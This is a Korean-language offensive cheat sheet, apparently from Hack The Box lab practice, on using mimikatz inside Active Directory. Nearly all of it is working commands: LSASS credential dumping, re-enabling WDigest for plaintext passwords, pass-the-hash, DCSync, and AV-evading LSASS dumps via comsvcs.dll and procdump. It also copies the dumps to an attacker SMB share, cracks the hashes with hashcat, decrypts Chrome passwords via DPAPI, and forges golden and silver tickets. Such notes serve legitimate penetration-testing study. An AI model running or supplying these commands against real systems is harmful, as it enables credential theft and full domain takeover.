# Mimikatz

# AD 내부침투 — mimikatz

---

## 개념

mimikatz는 Windows 자격증명 덤프의 사실상 표준 도구다. LSASS(Local Security Authority Subsystem Service) 프로세스 메모리에서 로그온한 사용자의 NTLM 해시, Kerberos 티켓, 평문 패스워드(WDigest 활성 시), DPAPI 키 등을 추출한다.

실행에는 SeDebugPrivilege가 필요하며, 이는 로컬 관리자 계정으로 실행하면 `privilege::debug` 명령으로 활성화할 수 있다. UAC가 활성화된 환경에서는 관리자 권한으로 실행된 프로세스(관리자로 실행)에서만 동작한다.

Windows 8.1/Server 2012 R2 이후부터 WDigest가 기본 비활성화되어 평문 패스워드 추출이 차단되었다. 그러나 레지스트리 수정으로 WDigest를 활성화한 뒤 피해자가 재로그인하면 이후 다시 평문 패스워드를 추출할 수 있다.

AV/EDR에서 mimikatz.exe를 탐지하는 경우가 많으므로, 메모리 로드, 이름 변경, LSASS 덤프 후 오프라인 파싱 등의 우회 방법을 활용한다.

---

## 기본 설정

### Windows CMD에서 찾기

```cmd
where.exe /r C:\Tools mimikatz.exe
where.exe /r C:\Temp mimikatz.exe
where.exe /r "%USERPROFILE%\Desktop" mimikatz.exe
where.exe /r "%USERPROFILE%\Downloads" mimikatz.exe
```

### Windows PowerShell에서 찾기

```powershell
$paths = 'C:\Tools', 'C:\Temp', "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads"
Get-ChildItem -Path $paths -Filter mimikatz.exe -File -Recurse -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName
```
`C:\` 전체 검색은 오래 걸릴 수 있으므로 파일을 둘 만한 폴더부터 확인한다. 결과가 없으면 Kali에서 실행 파일을 준비한다.

### Kali에서 다운로드하고 Windows로 전송

```bash
mkdir -p ~/tools/mimikatz
cd ~/tools/mimikatz
wget -O mimikatz_trunk.zip 'https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip'
unzip mimikatz_trunk.zip 'x64/mimikatz.exe'
cd x64
python3 -m http.server 8000
```

cmd에서 다운로드:
```cmd
mkdir C:\Temp
curl.exe --noproxy "*" http://<칼리IP>:8000/mimikatz.exe -o C:\Temp\mimikatz.exe
dir C:\Temp\mimikatz.exe
C:\Temp\mimikatz.exe
```
powershell에서 다운로드:
```powershell
New-Item -ItemType Directory -Path C:\Temp -Force | Out-Null
Invoke-WebRequest -Uri 'http://<칼리IP>:8000/mimikatz.exe' -OutFile 'C:\Temp\mimikatz.exe' -UseBasicParsing
& 'C:\Temp\mimikatz.exe'
```

다운로드 후 기본 권한 설정:
```bash
# 권한 활성화
privilege::debug 
# -> Privilege '20' OK  (성공)
# -> ERROR kuhl_m_privilege_simple ; RtlAdjustPrivilege (20) c0000061 (실패 -> 관리자 권한 부족)

# 버전 확인
version

# 종료
exit
```

---

## LSASS 자격증명 덤프 (핵심)

가장 많이 쓰는 명령이다. 현재 로그온한 모든 사용자의 자격증명을 한 번에 출력한다.

```bash
# 전체 자격증명 덤프
sekurlsa::logonpasswords

# 출력 항목
# - Username, Domain
# - NTLM 해시 (msv 패키지)
# - SHA1 해시
# - 평문 패스워드 (WDigest 활성 시)
# - Kerberos 티켓 (TGT, TGS)

# 특정 패키지만 (속도 빠름)
sekurlsa::msv          # NTLM 해시만
sekurlsa::wdigest      # WDigest 평문 패스워드
sekurlsa::kerberos     # Kerberos 자격증명
sekurlsa::tspkg        # TS 패키지
sekurlsa::credman      # 자격증명 관리자
sekurlsa::dpapi        # DPAPI 마스터 키
```

---

## WDigest 평문 패스워드 활성화 (Windows 10+)

Windows 10 이후 WDigest가 기본 비활성화되어 있다. 레지스트리 수정으로 다시 활성화하면 이후 로그인한 사용자의 평문 패스워드를 추출할 수 있다. 재부팅 없이 적용되지만, 현재 이미 로그인된 세션에는 효과가 없어 재로그인을 기다려야 한다.

```bash
:: mimikatz에서 직접 수정
misc::wdigest

:: 또는 레지스트리 직접 수정
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest ^
  /v UseLogonCredential /t REG_DWORD /d 1

:: 확인
reg query HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential

:: 피해자 재로그인 후
sekurlsa::wdigest
```

---

## Kerberos 티켓 추출

```bash
# 모든 세션의 티켓을 kirbi 파일로 저장
sekurlsa::tickets /export

# 현재 세션 티켓 목록 + 저장
kerberos::list /export

# 특정 LUID 세션의 티켓 (klist 결과에서 LUID 확인)
sekurlsa::tickets /export /luid:0x1234

# 기존 `sekurlsa::tickets | findstr /i "krbtgt"`는 Mimikatz 내부에서 실행할 수 없음
# TGT 확인: 출력에서 krbtgt 항목 확인
sekurlsa::tickets
```

---

## Pass-the-Hash

```bash
# 새 프로세스 실행 (현재 세션 영향 없음)
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<NTLM> /run:cmd.exe
sekurlsa::pth /user:john /domain:corp.local /ntlm:<NTLM> /run:powershell.exe

# 로컬 계정
sekurlsa::pth /user:Administrator /domain:. /ntlm:<NTLM> /run:cmd.exe

# AES 키 사용 (더 스텔스)
sekurlsa::pth /user:Administrator /domain:corp.local /aes256:<AES256> /run:cmd.exe
```

---

## SAM 덤프 (로컬 계정 해시)

```bash
# SYSTEM 권한으로 승격 후 SAM 덤프
token::elevate
lsadump::sam

# LSA secrets (서비스 계정 패스워드, 캐시된 크레덴셜 등)
lsadump::secrets

# 캐시된 도메인 자격증명 (오프라인 로그인 시 사용되는 자격증명)
lsadump::cache
```

---

## DCSync (원격 해시 추출)

DC에서 실행할 필요 없이, DCSync 권한(Domain Admin 또는 직접 부여된 복제 권한)으로 원격에서 해시를 추출한다.

```bash
# 특정 계정 해시
lsadump::dcsync /domain:corp.local /user:Administrator
lsadump::dcsync /domain:corp.local /user:krbtgt

# 전체 도메인 덤프
lsadump::dcsync /domain:corp.local /all /csv
```

---

## LSASS 메모리 덤프 (AV 우회 — 오프라인 파싱)

AV가 mimikatz.exe를 탐지하는 경우, LSASS 메모리를 덤프 파일로 저장한 뒤 다른 머신에서 파싱한다. 덤프 생성 자체도 탐지·차단될 수 있다.

### 방법 1 — 작업 관리자 (GUI)

작업 관리자를 관리자 권한으로 열고 `lsass.exe`의 덤프 파일을 만든다. 완료 창에 표시된 경로가 실제 저장 위치다.

```cmd
:: Task Manager (GUI)
:: 세부 정보 탭 -> lsass.exe 우클릭 -> 덤프 파일 만들기
:: C:\Users\<user>\AppData\Local\Temp\lsass.DMP 생성
:: 실습 예시: C:\Users\HTB-ST~1\AppData\Local\Temp\lsass.DMP
```

### 방법 2 — ProcDump (CMD)

`procdump.exe`가 있는 경우 관리자 CMD에서 다음 중 한 명령을 실행한다. `-ma`는 전체 덤프, `-r`은 프로세스 복제본을 사용한 덤프다.

```cmd
:: procdump (Sysinternals)
procdump.exe -ma lsass.exe lsass.dmp
:: 복제본 덤프
procdump.exe -ma -r lsass.exe lsass.dmp
```

### 방법 3 — comsvcs.dll (PowerShell)

Windows 기본 파일인 `comsvcs.dll`을 사용한다. 관리자 PowerShell에서 LSASS PID를 구해 `C:\Temp\lsass.dmp`에 저장한다.

```powershell
# comsvcs.dll (Windows 기본 내장, 관리자 PowerShell)
New-Item -ItemType Directory -Force C:\Temp | Out-Null
$lsassProcessId = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsassProcessId C:\Temp\lsass.dmp full
```

### 방법 4 — comsvcs.dll (CMD)

CMD에서는 `tasklist`로 확인한 실제 PID를 `<PID>` 자리에 넣는다.

```cmd
:: GUI 없이 CMD에서 PID 확인 후 덤프 생성
tasklist | findstr lsass
mkdir C:\Temp
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Temp\lsass.dmp full
```

### 방법 5 — createdump (.NET Runtime)

기존 `createdump` 예시다. 아래 경로에 실행 파일이 있는 환경에서 사용한다.

```cmd
:: createdump (.NET Runtime 포함 환경, 실제 파일 존재 여부 확인)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\createdump.exe -u -f lsass.dmp <PID>
```

### 덤프 전송 — SMB

Pwnbox에서 SMB 공유를 연다. `<칼리IP>`는 현재 Pwnbox VPN IP다. Windows에서는 덤프 생성 방법에 맞는 파일을 전송한다. 다른 전송 방법과 해시 비교는 [Windows → Linux](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/file-transfer/windows-to-linux.md)에 정리한다.

```bash
# Pwnbox: 이 터미널은 전송이 끝날 때까지 켜 둔다
mkdir -p "$HOME/Documents"
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support susshare "$HOME/Documents"
```

작업 관리자에서 생성한 덤프는 완료 창에 표시된 폴더로 이동해 전송한다. `cd`에는 파일명 `lsass.DMP`를 넣지 않는다.

```cmd
:: 대상 Windows CMD: 작업 관리자가 표시한 폴더에서 실행
cd /d "C:\Users\HTB-ST~1\AppData\Local\Temp"
move lsass.DMP "\\<칼리IP>\susshare"
```

원본을 남기려면 PowerShell에서 `Copy-Item`을 사용한다. 작업 관리자 덤프는 완료 창의 경로를, `comsvcs.dll` 덤프는 지정한 `C:\Temp` 경로를 사용한다. ProcDump와 `createdump` 예시의 상대 경로 `lsass.dmp`는 명령을 실행한 폴더에 저장되므로 실제 저장 경로를 넣는다.

```powershell
# 대상 Windows PowerShell: 작업 관리자 덤프
Copy-Item -LiteralPath 'C:\Users\HTB-ST~1\AppData\Local\Temp\lsass.DMP' -Destination '\\<칼리IP>\susshare\lsass.DMP'

# 대상 Windows PowerShell: 위 comsvcs.dll 덤프
Copy-Item -LiteralPath 'C:\Temp\lsass.dmp' -Destination '\\<칼리IP>\susshare\lsass.dmp'
```

`move`는 전송 후 Windows 원본을 지우고 `Copy-Item`은 남긴다. 둘 다 SMB 전송이다. 이번 실습에서 두 명령의 성공 여부가 달랐던 원인은 확인되지 않았다.

### Pypykatz 설치 — Pwnbox

Pypykatz는 덤프를 분석할 Pwnbox에 설치한다. 배포판에 패키지가 있으면 다음 명령을 사용한다.

```bash
sudo apt update
sudo apt install python3-pypykatz
```

패키지 대신 Python 가상환경에 설치하는 방법도 있다. 시스템 Python과 분리되어 설치되며, 아래 분석 명령에서 가상환경의 `pypykatz` 경로를 사용한다.

```bash
python3 -m venv ~/pypykatz-venv
~/pypykatz-venv/bin/python -m pip install pypykatz
```

### 덤프 분석 — Pypykatz

Pwnbox에서 전송한 파일명에 맞춰 명령을 실행한다. 작업 관리자 덤프는 `lsass.DMP`, 위 명령행 덤프는 `lsass.dmp`다. 아래 첫 명령은 배포판 패키지로 설치했을 때의 예시다.

```bash
# Pwnbox: 전송한 파일명에 맞춰 실행
cd "$HOME/Documents"
pypykatz lsa minidump lsass.DMP
pypykatz lsa minidump lsass.dmp
pypykatz lsa minidump lsass.dmp --json   # JSON 출력
```

가상환경에 설치했다면 같은 폴더에서 다음 명령을 사용한다.

```bash
~/pypykatz-venv/bin/pypykatz lsa minidump lsass.DMP
```

### NT 해시 크래킹 — Hashcat

Pypykatz 출력의 `MSV` → `NT`가 NT 해시다. 32자리 16진수 값만 사용하며 사용자 이름, `SHA1` 값, `lsass.DMP` 파일을 Hashcat에 넣지 않는다. 해시 하나를 직접 입력할 수 있다.

```bash
hashcat -m 1000 '<NT_HASH>' /usr/share/wordlists/rockyou.txt
```

해시를 파일로 저장해 크래킹하려면 다음 순서로 실행한다. `<NT_HASH>`를 실제 `NT` 값으로 바꾸고, 여러 해시라면 한 줄에 하나씩 저장한다.

```bash
printf '%s\n' '<NT_HASH>' > ntlm.hash
cat ntlm.hash
hashcat -m 1000 -a 0 ntlm.hash /usr/share/wordlists/rockyou.txt
hashcat -m 1000 ntlm.hash --show
```

`-m 1000`은 NTLM/NT 해시, `-a 0`은 워드리스트 공격이다. `--show`는 크래킹된 결과를 다시 표시한다. `lsadump::cache`의 DCC2는 모드 `2100`, 네트워크에서 캡처한 NetNTLMv2는 모드 `5600`이므로 구분한다. 추가 옵션과 룰은 [Hashcat](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/password-cracking/hashcat.md)과 [Windows/AD 해시 종류](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/password-cracking/hash-types/windows-ad.md)를 참고한다.

---

## 레지스트리 하이브 분석 (SAM/SYSTEM/SECURITY)

아래 하이브 저장·분석 명령은 LSASS 메모리 덤프와 별개다. 기존 명령을 그대로 둔다.

```bash
:: impacket 파싱을 위한 레지스트리 하이브 저장 (타겟 Windows에서 실행)
reg save HKLM\SYSTEM system.hive
reg save HKLM\SAM sam.hive
reg save HKLM\SECURITY security.hive
:: -> 파일을 칼리로 전송 후
```

```bash
# 칼리에서 hive 파일 파싱
impacket-secretsdump -system system.hive -sam sam.hive -security security.hive LOCAL
```

---

## 자격증명 관리자 덤프

```bash
# Windows 자격증명 저장소
sekurlsa::credman

# DPAPI 마스터 키 (브라우저 저장 패스워드 복호화에 사용)
sekurlsa::dpapi

# 시스템 DPAPI 키 추출
lsadump::dpapi /system

# 사용자 DPAPI 보호 데이터 복호화
dpapi::cred /in:C:\Users\john\AppData\Roaming\Microsoft\Credentials\<GUID>
dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data"
```

---

## Golden / Silver Ticket 생성

```bash
# Golden Ticket 생성 + 주입
kerberos::golden /user:Administrator /domain:corp.local ^
  /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX ^
  /krbtgt:<KRBTGT_NTLM> ^
  /id:500 /groups:512,513,518,519,520 /ptt

# Silver Ticket 생성 + 주입
kerberos::golden /user:Administrator /domain:corp.local ^
  /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX ^
  /target:server01.corp.local ^
  /service:CIFS ^
  /rc4:<서비스계정_NTLM> /ptt
```

---

## 원격 실행 (Linux)

```bash
# impacket-secretsdump (자격증명 있을 때)
impacket-secretsdump corp.local/Administrator:'Password1!'@<IP>

# NTLM 해시로
impacket-secretsdump -hashes :<NTLM> corp.local/Administrator@<IP>

# Kerberos 인증
export KRB5CCNAME=admin.ccache
impacket-secretsdump -k -no-pass corp.local/Administrator@dc.corp.local

# 특정 계정만
impacket-secretsdump -just-dc-user krbtgt corp.local/Administrator:'Password1!'@<DC_IP>
```

---

## 출력 해석

```
# sekurlsa::logonpasswords 출력 예시
Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : CORP$               <- 컴퓨터 계정
Domain            : CORP
...
         * Username : john
         * Domain   : CORP
         * NTLM     : <32바이트 NTLM 해시>
         * SHA1     : <40바이트 SHA1 해시>
         * Password : (null)            <- WDigest 비활성 시
         * Password : Password1!       <- WDigest 활성 시 평문
```

---

## 흐름

관리자 권한 셸 확보 → privilege::debug → sekurlsa::logonpasswords → 해시/티켓 추출 → PtH / PtT / DCSync → 권한 상승
